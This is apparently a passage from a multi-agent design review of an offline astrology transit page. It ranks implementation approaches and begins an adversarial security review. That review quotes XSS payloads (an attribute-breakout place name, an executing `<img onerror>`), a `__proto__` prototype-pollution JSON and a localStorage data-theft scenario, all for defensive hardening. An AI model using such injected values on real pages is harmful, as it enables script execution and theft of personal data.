| A9 | **A verification state is user-reachable through the URL hash (`#asof=…`), and AC-37 calls the mechanism "not a primary user control".** It is off the page's controls, but it is on the address bar; a user can land in it, and it suspends the clock. The Architect mitigates with a pinned red banner and timer suspension, which is good. Residual: a bookmarked hash revisits a frozen instant, and a saved bookmark is indistinguishable from normal use at a glance. | Low | Keep the banner; additionally put the verification instant in `document.title` and refuse to persist the hash if the birth data is absent. Confirm in the Step 6 adversarial pass whether the hash must be removed when the operator decides D6. |
| A10 | **The rendering plan contains a small internal contradiction.** L6 is described both as "swap the DOM in one synchronous step per tick (render table + SVG into a detached fragment, then replace)" and as "only rows whose serialised content changed are patched (keyed by transit id)". These are two different strategies; if the Builder mixes them, AC-55 ("no observable state where one has the new data and the other the old") can break during the patch. | Medium | Choose one: (a) full fragment swap of both containers in one task (simplest, guarantees AC-55) with explicit scroll restoration, or (b) keyed patching performed for **both** containers inside a single `requestAnimationFrame` callback so no paint can interleave. State which in Step 7. |
| A11 | **ΔT is applied but its sign is nowhere pinned in the design.** The page supplies UTC; VSOP/Meeus series take TT; the library carries its own ΔT model. TT = UT + ΔT. A sign error or a units error (seconds vs days) is a classic same-model defect and would double the Moon discrepancy rather than produce a gross error, so the 0.1° tolerance at low latitudes and the 404-sample run would not necessarily fail loudly. | Medium | Add an explicit unit test with a known ΔT (e.g. 2026-11-15, ΔT ≈ 75.6 s) asserting TT−UT has the correct sign and magnitude, and a step-9 requirement that at least one AC-23 instant be compared with the reference labelled **TT**, as the Architect already proposed. |
| A12 | **Pre-existing smaller edge cases, each visible if wrong (so not silent), listed for completeness.** (i) The ±36 h offset probe in the time resolver misses discontinuities larger than 36 h (e.g. a zone that skipped a calendar day), mislabelling a valid time as a gap. (ii) The stored DST "first/second occurrence" choice can become invalid if the browser's tzdata later disagrees about that date. (iii) The place-list contents and counts ("107 Italian provincial capitals", ~195 capitals, Reykjavík 64.1°N) are [RECALLED], not measured. | Low | (i) Widen the probe or accept the visible "non-existent time" message (it is a visible failure, Art. 17). (ii) Re-validate stored inputs on load and show the existing "record discarded" path if they no longer resolve. (iii) Contingent on the operator's answer to Step 2 item 7 (AC-09); the list itself is Should-have. |

**Scalability and dependency notes for A (not separate findings).** Runtime scalability is a non-issue: ≤100 aspect lines, ~22 markers, 10-body evaluation measured at 0.18 ms and a 30 s tick. The real dependency risk is the vendored blob (R2) and the library's ΔT extrapolation after ~2030 (R1), both already mitigated by the SHA-256 record and the 2100 test. The licence (MIT) is clean. The one dependency the recommendation leans on that is *not* thick — Approach A's dense-sweep margin — is A3(b).

### Approach B — Own truncated VSOP87D + Meeus (Moon, Pluto); the fallback

Built on the Architect's own trade-offs (more own code, thin dense margin, build-time extraction). It is a **better-understood but riskier** substitute for A, not a better result.

| # | Finding | Severity | Mitigation |
|---|---------|----------|-----------|
| B1 | **The dense margin is thin and cut-dependent.** At the 1e-4 cut the dense worst case is Mars 0.054° against a 0.1° requirement — **1.8×**, and 404-sample runs under-read it (0.035°). Only at 3e-5 (0.030°, 3.4×) or 1e-5 (0.011°, 9×) is there comfort. The Architect's Approach B text describes the "3e-5 cut" but the option table still shows the 1e-4 figure, so the Builder could ship the thin cut. | **High** (if B is adopted) | If B is ever promoted, fix the cut at **1e-5 or finer**, state it as a build constant, and make the dense sweep (not the 404 run) the acceptance gate. Otherwise keep A. |
| B2 | **More own astronomy code = more of exactly the failure mode the Architect demonstrated on itself.** The Architect's own first VSOP Sun result was off by 100× until Horizons caught the double light-time iteration. B writes precession, nutation, aberration, light-time and Pluto validity by hand; each is a place for that class of bug, and the independent check is the same AC-23 set that is weakest for outer bodies. | Medium | Keep A as primary (fewer own equations). If B is adopted, require a per-correction unit test reproducing the Architect's aberration/nutation magnitudes (0.0058–0.0066°, 0.0052–0.0062°) and the 100× light-time regression as a named test. |
| B3 | **Build-time data extraction from npm `astronomia` is an unverified manual step with provenance risk.** The data is copied out of a third-party package at build time; a transcription or version slip changes the numbers without failing a compile. | Medium | Record the exact `astronomia` version and a hash of the extracted data in the cycle record; regenerate deterministically from a script rather than by hand. |

Verdict on B: **acceptable with mitigations only as the fallback**, but riskier than A (thinner margin, more own code); do not promote it in this cycle.

### Approach C — JPL approximate Keplerian elements (Standish) + Meeus Moon/Pluto

| # | Finding | Severity | Mitigation |
|---|---------|----------|-----------|
| C1 | This is the one approach the evidence **cleanly disqualifies**, and the disqualification is independent of the Architect's own prototype (JPL's own published Jupiter 400″ / Saturn 600″ nominal heliocentric errors already reach 0.111°/0.167°, and Table 1 is invalid after 2050 by JPL's statement). No new critique is needed; I record that the rejection is on evidence, and that the **only** way to make C viable is a tolerance relaxation to ~0.4°, which would let the 1° Moon orb flip often (A9's stated concern). | — | None needed. **Unacceptable**; do not revisit this cycle. |

### Approach D — Precomputed tables from the reference ephemeris

| # | Finding | Severity | Mitigation |
|---|---------|----------|-----------|
| D1 | Rejected because the data would come from the same source as the AC-23 reference, destroying independence (Art. 20). I agree, and note the same objection **applies to Explorer Alt 5 and Alt 6** when a packet is generated from Horizons or Swiss (see below). The secondary size objection (Moon needs fine segments) is real but is the weaker reason. | — | None identified that keeps AC-23 clean. **Unacceptable** as stated; the independence objection is the operative one. |

### Approach E — Compile Swiss Ephemeris to WASM and embed

| # | Finding | Severity | Mitigation |
|---|---------|----------|-----------|
| E1 | Rejected for shipping on licence contamination (GPL/AGPL) and an untested `file://` blob-instantiation step. Correct, and it is usefully retained as the **Step 9 reference**. One caveat to record: retaining untested WASM as a *reference* is fine only if the licence question stays outside the shipped artifact; the validation matrix must say the reference is not distributed. | Low | Keep E as a test-only reference; state in the matrix that it is not shipped. **Unacceptable for shipping.** |

### Explorer Alternative 1 — "Cancelli" (natal chart as fixed gate arcs; transit is a pointer)

| # | Finding | Severity | Mitigation |
|---|---------|----------|-----------|
| X1.1 | **It contradicts a Must-have AC and the Explorer did not flag this.** AC-50 requires "each active transit is drawn as a **line connecting** the transiting body to the natal point" in the **default** view. Alt 1 explicitly makes "spaghetti lines disappear from the default view; lines appear only for the selected transit." That is a direct violation of AC-50 unless the AC is rewritten — i.e. a Step-2 reopen, not a design choice. | **High** | Either reject Alt 1 for this cycle, or (if the operator wants the gate visual) send AC-50 back to Step 2 with the change stated, not smuggled. |
| X1.2 | The claimed per-tick saving ("lookup of 10 longitudes, not 10 × 12 comparisons") is explicitly disclaimed by the Explorer as "trivial and not the point", and I agree — 120 comparisons are nanoseconds. Do not adopt Alt 1 for performance. | Low | None; recorded so the performance argument is not used later. |

Verdict: **unacceptable this cycle** (Fails AC-50; requires reopening Step 2 for a visual-language change). Its "orb as a visible width" idea is a possible *future* enhancement, not this cycle.

### Explorer Alternative 2 — "Foglie su stelo" (glyph de-overlap by radial lanes)

| # | Finding | Severity | Mitigation |
|---|---------|----------|-----------|
| X2.1 | This is a **genuine improvement on an unprototyped Must-have** (AC-59). It replaces the Architect's iterative relaxation (R8, "not prototyped") with a deterministic greedy lane assignment: same input → same layout, radial stems keep the true longitude for AC-49, no convergence question. It does not touch any AC's wording. | Low | **Adopt as the AC-59 implementation** (or as the fallback if the relaxation misses the disjointness check). Keep the Architect's `getBBox` disjointness test as the gate. |
| X2.2 | Residual: lane count is bounded by cluster size, but a very tight cluster pushes glyphs far out radially and may collide with the adjacent ring/labels; the "bush" can grow unboundedly in principle. | Low | Cap lanes (e.g. 3–4) and overflow the rest to the legend/table below the cap; state the cap in Step 7. |

### Explorer Alternative 3 — "Tavola anatomica" (numbered discs; glyphs to legend/table)

| # | Finding | Severity | Mitigation |
|---|---------|----------|-----------|
| X3.1 | Removes the AC-58 font/emoji risk **from the wheel** (the highest-risk surface) and gives a human-readable wheel↔table correspondence. Discs are plain SVG circles with digits, no exotic font. This is the cleanest mitigation for A5 and X2/A6. | Low | Adopt as a mitigation for AC-58: numbered discs on the wheel, glyphs + Italian names in the legend and the table's first column. Combined with Alt 2 lanes, both the deformation and the font risk are handled. |
| X3.2 | **Interpretation question the Explorer did not raise:** AC-58 says "Sign and body glyphs render legibly… Every body also has a text label in the table." Moving all glyphs off the wheel is compatible with AC-58's letter (glyphs still render, in legend/table), but the operator's request ("evidenziare … sul diagramma") may expect symbols on the diagram. This is a clarification, not an infeasibility. | Medium | Confirm with the operator (a one-line clarification, not a Step-2 reopen) before choosing Alt 3 as the primary; or show *both* a small glyph and a number if the font check passes in SVG. |

### Explorer Alternative 4 — "Il cono" (birth-time interval; certo/possibile/escluso)

| # | Finding | Severity | Mitigation |
|---|---------|----------|-----------|
| X4.1 | It converts a Should-have switch (AC-17) into a **different data model** that touches Must-haves: AC-28/29 (aspect detection), AC-54 (diagram set = table set — a "possibile" transit is not a fixed set element), AC-42/44, and AC-49/59 (natal points become arcs). That is a Step-2 reopen of several ACs, plus new UI surface (interval presets) and new rendering. | **High** | Reject for this cycle. If wanted later, reopen AC-17/28/29/49/54 explicitly in a new cycle; keep the Architect's local-noon + per-body-uncertainty refinement as the proportionate answer now. |
| X4.2 | The three-state transit status is conceptually attractive and does answer "what if the time is 'circa le 15'", but it is scope growth against an operator who has asked for a real-time natal-vs-transit page, not an uncertainty-quantification tool. | Medium | Defer; record as a candidate for a future cycle. |

### Explorer Alternative 5 — "Pacchetto a strati" (ephemeris as a versioned data packet)

| # | Finding | Severity | Mitigation |
|---|---------|----------|-----------|
| X5.1 | It is the most interesting long-term answer to D1 (turns "scorporo" into a file move), but it **re-introduces the exact independence problem of Approach D**: a packet generated from Horizons/Swiss is a copy of the reference; its in-packet self-test pairs are self-referential and prove only integrity, not correctness. The Explorer itself flags "a packet is unverified input". | **High** | Do not adopt this cycle. If adopted later, generate the packet from an engine *different* from the AC-23 reference and record provenance; keep the self-test as an integrity check only, never as the accuracy check. |
| X5.2 | Two of its three loading modes sit on thin ice for AC-01/AC-02: a sibling `<script src="ephemeris.js">` is a second file (breaks "single HTML file", AC-01) and a `<input type=file>` adds a user step (touches AC-19). Only the inline mode preserves AC-01/02, and then it is just Approach A with extra machinery. | Medium | If ever pursued, use the inline mode for the shipped artifact and treat the sibling/script-file modes as the *later, post-D1* phase. |
| X5.3 | The evaluator must itself handle the frame (date vs J2000 ecliptic) and ΔT; a naive polynomial evaluator silently produces a ~1.4° error (see A1) or a ΔT error. A data packet makes the frame **less** visible, not more. | Medium | Mandatory if adopted: the packet format must declare its reference frame and time scale explicitly, and the loader must reject a packet whose declared frame/time scale is not the expected one. |

Verdict: **unacceptable this cycle** (scope + independence). Genuinely valuable for the later phase D1 anticipates.

### Explorer Alternative 6 — "Il cielo che parla da solo" (viewer with no engine + separate tool page)

| # | Finding | Severity | Mitigation |
|---|---------|----------|-----------|
| X6.1 | It directly contradicts AC-01/AC-02's spirit (one self-contained offline file) and the operator's "solo javascript su browser" as interpreted (A2): the delivered experience becomes a *two-artifact workflow* with a packet that expires. It also risks AC-19 (first chart < 2 min) because the user must first obtain a natal packet from the other page. | **High** | Reject for this cycle. It is the boldest idea in Step 4 and it is genuinely good for a future, larger product; it is out of scope for a single-file local page. |
| X6.2 | The interpolation accuracy ("far better than 0.1° at 10-minute spacing even for the Moon") is explicitly unverified by the Explorer ("I have not checked this numerically"). A 10-minute Moon spacing is ~0.09° of motion per sample; cubic interpolation error is small but the *claim* is unmeasured, and the Moon is the worst case for the whole tolerance. | Medium | Do not rely on it; if ever pursued, measure against the same references as AC-23 before adopting. |
| X6.3 | The natal packet is stored in `localStorage` and produced once by a tool page: a stale/incorrect packet silently yields a wrong natal chart, i.e. a Q5 violation moved to a storage artifact. | Medium | Would require the same versioning/validation discipline as the current storage design; another cost against adopting it now. |

### Explorer Alternative 7 — "Il cielo come orologio" (motion tails; the wheel as a clock)

| # | Finding | Severity | Mitigation |
|---|---------|----------|-----------|
| X7.1 | A modest, compatible enhancement: the Architect already computes speed for AC-31/34 and shows none of it visually. Arrows for applying/separating are genuinely useful and touch no AC. | Low | Optional; if adopted, tie the arrowhead to the existing applying/separating flag (no new computation). |
| X7.2 | Risk of **confusing motion length with orb width**, and of scope creep: a length-proportional tail is a new visual quantity that the ACs do not test and the collision/legibility fixtures (AC-59) do not cover. It is not required by the operator and adds to the unprototyped rendering surface. | Medium | Keep out of the Must-have path; if added, give it a legend entry and extend the AC-59 fixture, and never let the tail overlap the aspect line's own encoding. |

### Explorer Alternative 8 — "Due voci" (two labelled description voices)

| # | Finding | Severity | Mitigation |
|---|---------|----------|-----------|
| X8.1 | **Under the revised D5 it is not required this cycle**, and building it would violate D5 (Alli out of scope) by creating a second, Alli-labelled voice with nothing licensed to fill it. Reject the *build*. | Low | Do nothing now; D5 has removed the need. |
| X8.2 | **The seam the operator wants kept costs essentially nothing now, and I judge it worth keeping.** Approach A already routes every description through one pure function `describeTransit(t)` reading one L0 table; the pluggability is therefore already structural. Making the seam explicit costs: one extra field on the description result (`source`), one `data-source` attribute on the table row/tooltip, and one footer line naming the source. No new UI, no new state, no AC change. Later, "Alli replaces Wikipedia" becomes a swap of L0's keyword table + the source label. | Low | Keep the seam: have `describeTransit` return `{ text, nature, source }` and render `data-source` + a footer source line; **do not** build a second voice, and do not put Alli's name or concepts anywhere in the page this cycle. This satisfies the operator's revision at near-zero cost and does not contradict A6's "keep the library behind C2". |
| X8.3 | Residual: if the Builder blends a second source into the same sentence later, the CC BY-SA share-alike boundary and the possible framework contradiction the Explorer described reappear. The *seam* must be a per-source boundary, not a merged string. | Low | Document in Step 7 that future sources are added as separate labelled entries with their own attribution, not merged into Voce 1's sentence. |

### Explorer Alternative 9 — "Il transito che vince" (labelled provocation)

Not a proposal (it drops the required table). Its only salvageable element is an emphasis ranking ("transito principale"), which is a **new feature not in the spec** and therefore out of scope; if ever wanted it would be a Nice-to-have added via Step 2, not adopted here. No severity assigned; recorded so it is not mistaken for an approach. Note that AC-44 (sort by orb) and AC-45 (≤0.5° emphasis) already give a usable ranking without a new control.

### UX Coherence — Q3 and Q5, addressed independently (mandatory standing items)

I address these from scratch, not by paraphrasing Steps 2 and 3. (Steps 2 and 3 both contained the UX Coherence block, so there is no process finding; see the process note above.)

**Q3 — Can the user reach an inconsistent state? Yes, several, and two are not fully closed by the current design.**

| Inconsistent state | Reachable how | Covered by | Residual gap |
|---|---|---|---|
| Zone ≠ longitude on the manual path (AC-10) | User types lat/lon plus an IANA zone | AC-16 plausibility warning (3.5 h threshold) | **A one-hour slip passes silently.** The Architect measured [RAN] that Paris's zone at Rome's coordinates differs by only 0.17 h, and any wrong DST decision is 1 h — both far under 3.5 h. Legitimate cases reach 3.1 h, so the threshold cannot be lowered. The user therefore reaches an inconsistent state that produces a *wrong chart with a visible but ignorable* block (AC-11). |
| Coordinates from the list but an intentionally different zone | Not allowed on the list path (the list supplies both) — good | List design | None on the list path; the risk is entirely on the manual path. |
| Local time at a DST change | Gap / ambiguous | AC-14 reject / warn | Closed by design; residual: the chosen ambiguous interpretation can later disagree with a changed tzdata (A12). |
| Verification instant left frozen | URL hash `#asof=…`, then a bookmark | Banner + timer suspension (AC-37) | A bookmarked frozen instant looks like normal use at a glance (A9). |
| Two tabs open | Both write the versioned `localStorage` key | Versioned key, inputs only | Last-writer-wins; a tab can display a chart from data another tab just overwrote. Minor (derived values are recomputed), but it is a reachable "this tab disagrees with my stored data" state. |
| Clock changed while the page is open | OS change | Sanity range (2020–2100) + AC-20 display | A clock off by minutes or days stays inside the range and is undetected → see Q5. |

**Q3 mitigation:** the decisive defence is not AC-16 but the **AC-11 "dati interpretati" block**: it shows the applied UTC offset (including DST) computed from the chosen zone, the resulting UTC instant, latitude and longitude side by side, so the user can see a 1 h error if they know their offset. The manual path should additionally (a) show the local mean solar time implied by the longitude next to the zone offset, and (b) require an explicit acknowledgment when the two differ by more than ~1 h but less than the 3.5 h gross threshold — a *soft* notice that surfaces the otherwise-silent 1 h slip without rejecting legitimate extreme cases. This costs one derived line and one conditional notice; it closes the main Q3 hole.

**Q5 — Will wrong input produce silently wrong output? Yes; the design closes most routes but two remain.**

| Wrong input | Silent or visible? | Why |
|---|---|---|
| Mistyped date / wrong place from the list | Visible | The AC-11 block shows the interpreted date, place, coordinates and offset; the user is asked to check it. |
| Wrong zone (manual path), 1 h slip | **Silent** | Passes AC-16 (see Q3) and the AC-11 block still looks plausible; the Ascendant would be wrong by roughly 12–27° and the Moon by ~0.55°, which the user cannot detect. |
| Wrong device clock within 2020–2100 | **Silent-ish** | AC-20 displays local and UTC, but a clock wrong by hours is plausible-looking; the sanity range only catches wild values. |
| Unknown birth time not declared | Visible | AC-17 removes Asc/MC/houses and the Moon and says why. |
| Unknown zodiac/frame confusion | Visible by intent | AC-21 names tropical/geocentric; but see A1 (frame bug) — if the code uses the wrong ecliptic, nothing on the page reveals it. This is a Q5 route the UX design cannot close; only A1's test closes it. |
| Glyph renders as emoji | Meaning preserved | Text label always in the table (AC-58). |
| Stale data after a failed tick | Visible | Red banner + "DATI NON AGGIORNATI" overlay (AC-40). |

**Q5 mitigation:** (1) the manual-path soft notice in Q3 (surfaces the 1 h slip); (2) make AC-20's clock display more assertive — show "ora del dispositivo" as a labelled value the user can recognize as wrong, and add the same "if this date/time looks wrong, your device clock may be wrong" note next to it; (3) the frame-bug route is closed only by A1's epoch-diversity test, which is why A1 is High. Note the Architect deliberately did **not** put a "precisione ≤0,1°" line in the page (it would be an unverifiable in-product claim); I agree, and the honesty here is correct.

### Cross-cutting findings from the single-model risk (Article 3)

The task asks me to assume Steps 3 and 4 were written by the same model and to look for what such an author would not notice. I found these:

| # | Finding | Severity | Mitigation |
|---|---------|----------|-----------|
| M1 | **A test that passes at the one instant where the bug is invisible** (A1, the J2000 browser smoke test vs a 1.4° frame error at the range ends). Classic same-model blind spot: the check mirrors the code's own assumption. | **High** | See A1: test at 1900 and 2100, not only J2000. |
| M2 | **A rounding rule asserted by example but not stated as a rule** (A2: AC-27's 29.999° → 29°59′ requires truncation; a naive round gives 60′). Same-model trap: the AC looks satisfied because the author *wrote the examples from the intended rule*. | Medium | See A2: state "truncate" and add boundary fixtures. |
| M3 | **"Independence" asserted between references that share an ancestry** (A3: Horizons and Moshier are both JPL-derived; the library is tested *against* Horizons). The Architect half-flags it, then uses the agreement as if independent. | Medium | See A3: add a genuinely independent anchor; label the caveat. |
| M4 | **A Must-have criterion quietly treated as verified when it cannot be run here** (A4: AC-02 "zero network" left "PENDING until demonstrated"; Firefox in AC-01/58; interaction ACs). The Architect conflated blocked *automation* with blocked *inspection* and, in the same breath, wrote the glyph check as if an HTML-div screenshot settled an SVG-and-Firefox requirement (A5). | **High** | See A4/A5: separate manual from automated; require the SVG check and a Firefox run or an explicit conditional acceptance; never record a Must-have AC as met without the specific check. |
| M5 | **A Must-have rendering algorithm left unprototyped while the recommendation says "Medium on rendering/collision unknowns"** (AC-59 de-overlap, R8). The recommendation's own confidence admits it, but the risk sits on a Must-have. Mitigation is available (Alt 2/Alt 3) and the same model did not connect the two. | Medium | Adopt Alt 2's deterministic lane rule (and consider Alt 3's discs); prototype the fixture before Step 7 closes. |
| M6 | **The verification mechanism is itself part of the product surface** (A9: the `#asof` hash). A same-model author who wrote the hash for testing is unlikely to treat it as a user-facing state; the operator did. | Low | See A9. |

**Article 3 self-assessment.** Step 4 did supply genuinely different premises (Alt 1, Alt 6, and the "positions are an input, not a computation" challenge), so the step is not a restatement of Step 3 and the Coordinator's diversity concern is addressed. This Critic is the same model as Steps 3–4; I have compensated with three externally checkable measurements (the frame difference, the truncation trap) and by not accepting any Must-have as met on the strength of a screenshot or a self-claim. Where I could not measure (licence, Horizons figures, tzdata, Placidus), I say so rather than agreeing.

### Ranking (riskiest to least risky)

The task asks for riskiest → least risky; the role template phrases the same ordering as "least to most acceptable". Item 1 is the riskiest.

1. **Explorer Alt 6 — "viewer without engine + separate tool page".** Two-artifact workflow, unverified Moon interpolation, breaks AC-01/AC-02 intent and risks AC-19. Riskiest.
2. **Explorer Alt 4 — "Il cono" (birth-time interval).** Forces a Step-2 reopen of AC-17/28/29/49/54 and adds an interval-input surface and a three-state engine. High risk, high cost.
3. **Explorer Alt 5 — "ephemeris packet".** New data format plus an offline generator out of scope, and it re-creates Approach D's independence problem; only the inline mode preserves AC-01/02. High risk this cycle.
4. **Explorer Alt 1 — "Cancelli".** Violates the Must-have AC-50 (lines in the default view); requires a Step-2 visual-language change.
5. **Architect Approach C — JPL Keplerian elements.** Disqualified on the evidence (fails 0.1° for Jupiter/Saturn; Table 1 invalid after 2050).
6. **Architect Approach D — precomputed tables.** Destroyed by the independence requirement (Art. 20).
7. **Architect Approach E — Swiss Ephemeris WASM.** Licence contamination for shipping.
8. **Architect Approach B — own VSOP87D + Meeus.** Fallback only: thin dense margin (1.8× at the 1e-4 cut) and more own astronomy code.
9. **Explorer Alt 7 — motion tails.** Optional enhancement; scope creep and a new, untested visual quantity, but harmless if bounded.
10. **Explorer Alt 3 — numbered discs.** Low-risk mitigation for the AC-58 font/emoji trap; needs one operator clarification about glyphs on the wheel.
11. **Explorer Alt 2 — radial lanes.** Low-risk, deterministic replacement for the unprototyped AC-59 de-overlap; adopt.
12. **Explorer Alt 8 — "Due voci".** Reject the build (out of scope under revised D5), keep the seam at near-zero cost.
13. **Architect Approach A — embedded `astronomy-engine` + thin layers.** Least risky *provided* A1–A11 are mitigated; its accuracy is well-evidenced and D1's seam is already present.

### Verdict

**Unacceptable approaches (with reasons):**
- **Architect Approach C (JPL Keplerian/Standish).** Fails AC-22 for Jupiter and Saturn at 0.1° by JPL's own published errors, and Table 1 is invalid after 2050. No mitigation short of relaxing the tolerance, which the operator has fixed (D2).
- **Architect Approach D (precomputed tables from the reference).** The data would come from the AC-23 reference, destroying independence (Art. 20).
- **Architect Approach E (embedded Swiss WASM).** Licence contamination (GPL/AGPL) of the shipped single file. Acceptable **only** as a test reference.
- **Explorer Alt 1 (Cancelli).** Directly contradicts the Must-have AC-50 in its default rendering; adopting it requires reopening Step 2.
- **Explorer Alt 4 (Il cono).** Contradicts/supersedes several Must-have ACs (AC-28/29/54) and requires a Step-2 reopen; too large for this cycle.
- **Explorer Alt 5 (packet).** Scope (offline generator, new format, AC-01/02 tension) plus an independence problem; defer to the post-D1 phase.
- **Explorer Alt 6 (viewer without engine).** Breaks AC-01/AC-02 intent, adds a workflow step, and rests on an unmeasured interpolation claim. Defer.

**Acceptable with mitigations:**
- **Approach A (recommended).** Accept, subject to: A1 (epoch-diverse browser check), A2 (state truncation), A3 (add an independent anchor + dense sweep or soften the margin claim), A4 (use manual DevTools for AC-02 and manual interaction steps), A5 (SVG + Firefox glyph check or the path fallback), A6 (keep `Astronomy.*` inside C2 only), A7 (label the computation-vs-input uncertainty), A10 (pick one render-swap strategy), A11 (ΔT sign test). A8, A9, A12 are Low and can be documented.
- **Approach B.** Accept only as the fallback, and only at the 1e-5 (or finer) cut with a dense-sweep gate.
- **Alt 2 (radial lanes).** Adopt for AC-59; cap lanes and keep the `getBBox` disjointness gate.
- **Alt 3 (numbered discs).** Adopt as the AC-58 mitigation after a one-line operator clarification, or pair it with Alt 2.
- **Alt 7 (motion tails).** Optional; keep off the Must-have path and extend the AC-59 fixture if used.
- **Alt 8 (Due voci).** Keep the `{ text, nature, source }` seam and the per-source boundary; do **not** build the second voice.
- **Approach C/D/E** as Step-9 references (D/E) are fine; C is not viable even as a reference for this tolerance.

### Does anything stop the cycle or force a return to Step 2?

**No finding blocks the cycle, and nothing here requires Step 2 to be reopened, provided the unacceptable alternatives are rejected.** Specifically:
- Rejecting Alt 1, Alt 4, Alt 5 and Alt 6 keeps every AC intact and needs no reopen. If the operator wants Alt 1 or Alt 4, that is a genuine Step-2 reopen, not a design tweak, and it should be requested explicitly.
- One **clarification** (not a reopen) is advisable before choosing Alt 3: AC-58 does not say whether the glyphs must appear on the wheel or may live only in the legend/table. A one-line answer from the operator settles it.
- The **cycle-level risk** that should go to the Arbiter is not a defect in any approach but a verifiability gap: **AC-01, AC-02, AC-47, AC-51 and AC-58 are Must-have, and none of them can be fully *verified* on this machine without a human or a driver (D6 undecided).** "PENDING_HUMAN" is a legitimate Art. 16 status, but it must not be recorded as "met" at Step 12. My recommendation: Step 9 produces (a) the Node core results, (b) `--dump-dom`/`--screenshot` checks, and (c) written manual test scripts (Network tab for AC-02; click/hover/Esc and the SVG glyph check for AC-47/51/58; a Firefox run for AC-01/58), and AC-02/AC-58 stay explicitly **unverified until a named human performs those steps**.
- **D6 remains the one open operator decision** that Step 5 can only flag, not take: enabling automation for a different machine, or accepting the PENDING_HUMAN blocks with the operator as owner.

### Next step

Step 6 — DESTROYER, in a new session. Inputs for it: the adversarial surfaces the Architect already listed (place-name/date strings if `innerHTML` is ever used, the shared `file://` origin / `localStorage` readability by any other local page, the verification-hash path, the timer/clock edges, the `'unsafe-inline'` CSP, tzdata differences) plus the two Q5 routes I could not close (the 1 h manual-path zone slip; the wrong-epoch ecliptic frame that only a test, not a page element, can reveal). This session did not write code, did not create or modify any file in `C:\projects\astr` other than this append, did not start Step 6, did not close the cycle, and did not commit to git.

## Step 6 — Destroyer

[DESTROYER]: Adversarial review for cycle 001. I read Steps 1–5 and the two operator sections, `agents/04-destroyer.md`, the Step 6 section of `protocols/operational-cycle.md`, and Constitution Art. 5, 11, 16, 17, 20. I read Step 5 (Critic) so as not to duplicate it; I did **not** coordinate with it, and I attack what it did not. Target: the deliverable the Builder will actually produce — the Architect's **Approach A** (embedded MIT `astronomy-engine`, layered pure core, one immutable snapshot, SVG wheel + table, Placidus, `Intl` time zones, bundled place list, `localStorage`, URL-hash verification hook, meta CSP). I do not write code, do not start Step 7, do not rate everything Critical, and give a hardening path for every High/Critical item.

**Confidence:** High on the surfaces I executed here. Medium on the vectors that depend on Builder choices I cannot see (chiefly whether `innerHTML` is used at all) and on Firefox, which is not installed and which I could not test.

**Assumptions:**
- Environment: Windows desktop, Edge 157.0.4341.60 available, Firefox absent, DevTools remote debugging disabled by policy (Step 3 [RAN]); the page is opened by double-click under `file://` and the browser profile is shared with every other local page, including the pre-existing `epicycles*.html` in this very directory.
- Adversaries considered: **(a)** any other local HTML file the user opens in the same profile — needs no privilege beyond opening a file; **(b)** a value already sitting in `localStorage` or in the `#asof` URL; **(c)** a script inside the page (console, or injected); **(d)** the network is *not* assumed unavailable to *other* pages — it is only unavailable to this page by design.
- I do not require perfect security; this is a local, personal-use, offline page. I assess acceptable risk.
- Independence: overlaps with the Critic are marked "same class as Step 5 X#"; I move on to what is different.

**What I ran** (scratch `C:\Users\U422756\AppData\Local\Temp\opencode\destroy6`; nothing written to `C:\projects\astr`). All labelled **[RAN]**:

| Run | What it does | Result |
|---|---|---|
| `checks.mjs` (Node 26) | `JSON.parse` of `{"__proto__":{…}}`; a naive recursive deep-merge of that parsed object; numeric coercion of `"1e999"`, `""`, `"abc"`, `"91"`; `NaN` in an orb test; `Intl.DateTimeFormat` on an invalid zone | `JSON.parse` alone does **not** pollute `Object.prototype`; a naive recursive deep-merge of the parsed object **does** (`({}).polluted` became defined). `Number("1e999")` not finite; `parseFloat("")` = NaN; `Number.isFinite("91")` hygiene-only; `NaN <= orb` is **`false`** (a NaN longitude silently yields *no* transit); `Intl` throws `RangeError` on a bad zone |
| `inj.html` in headless Edge 157 under the Architect's exact meta CSP (`script-src 'unsafe-inline'`), via `--dump-dom` | (i) `innerHTML` string-concatenation with a crafted place `Roma" onmouseover="…`; (ii) an `innerHTML` `<img onerror>`; (iii) an `innerHTML` `<script>` | **(i)** attribute-context breakout succeeded — the injected `<span data-place="…">` carried a live `onmouseover` handler. **(ii)** the `<img onerror>` **executed** (`document.title` became `ONERROR-RAN`) *under the CSP*. **(iii)** the injected `<script>` did **not** execute (standard) |
| `siteA/a.html` then `siteB/b.html` (two different files, one profile dir), separate processes | write `astr.v1.natal` in A's process, read it in B's process | B read A's value — **shared `file://` origin confirmed independently** (same fact as Step 3 [RAN], re-verified) |

### Attack surface analysis

#### Approach A — embedded `astronomy-engine`, single offline HTML file

Severity is the impact if the vector is reached; exploitability is how reachable it is on this design. "Practical" = reachable by a normal user or an ordinary local file with no special skill; "theoretical" = needs unlikely conditions.

| # | Vector | Severity | Exploitability | Hardening path |
|---|--------|----------|----------------|----------------|
| P1 | **Birth data is readable by every other local page (shared `file://` origin).** `astr.v1.natal` holds date, time, coordinates and zone. Any local HTML the operator ever opens — including the `epicycles*.html` already here, a downloaded demo, an emailed file — can `localStorage.getItem("astr.v1.natal")` and, if it has network access (this page's CSP does not bind other pages), POST it away. The page's "nothing leaves the device" claim (A2/AC-18) is true of *this page* but not of the *origin*. | High (personal data) | Medium — requires the user to open another local file; no attacker-controlled server is needed | Not fixable behind the shared origin. (a) Reword the in-page claim to the exact truth: "questa pagina non invia dati; altri file locali aperti nello stesso profilo possono leggerli" — do not overpromise. (b) Minimise the stored payload (inputs only, already the design). (c) Offer the "Cancella dati" button plus a note that it clears only this page's copy. Optionally store under a name that signals sensitivity. Accept the residual: it is inherent to `file://`. |
| P2 | **A crafted/corrupted stored record yields a wrong chart or a crash on next load.** A buggy or hostile sibling page writes a malformed `astr.v1.natal` (`{"date":12345}`, `{"time":"99:99"}`, `{"manual":{"lat":"abc"}}`, a 5 MB blob). If the page parses then trusts it, one path crashes, the other computes garbage. | High | Medium-High — a *buggy* sibling page (the same codebase, `epicycles*`) can corrupt the key by accident | On load: parse in `try/catch`; validate against an explicit schema (typed fields, ranges); only `positionId` from the bundled list or `manual{finite lat∈[-90,90], finite lon∈[-180,180], tz∈whitelist}` is accepted; **any** failure discards the record with the existing visible "dati non più validi" notice (Art. 17) — never repair silently. Re-validate the DST interpretation the same way (Critic A12(ii)). |
